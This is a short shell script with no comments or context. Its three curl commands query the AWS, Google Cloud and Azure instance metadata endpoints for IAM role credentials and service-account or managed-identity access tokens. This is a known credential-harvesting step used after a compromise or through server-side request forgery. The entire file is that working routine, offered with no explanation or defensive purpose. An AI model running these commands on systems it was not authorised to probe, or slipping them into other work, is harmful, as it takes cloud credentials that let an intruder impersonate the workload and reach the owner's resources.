#!/bin/sh
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
curl -H 'Metadata: true' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01'
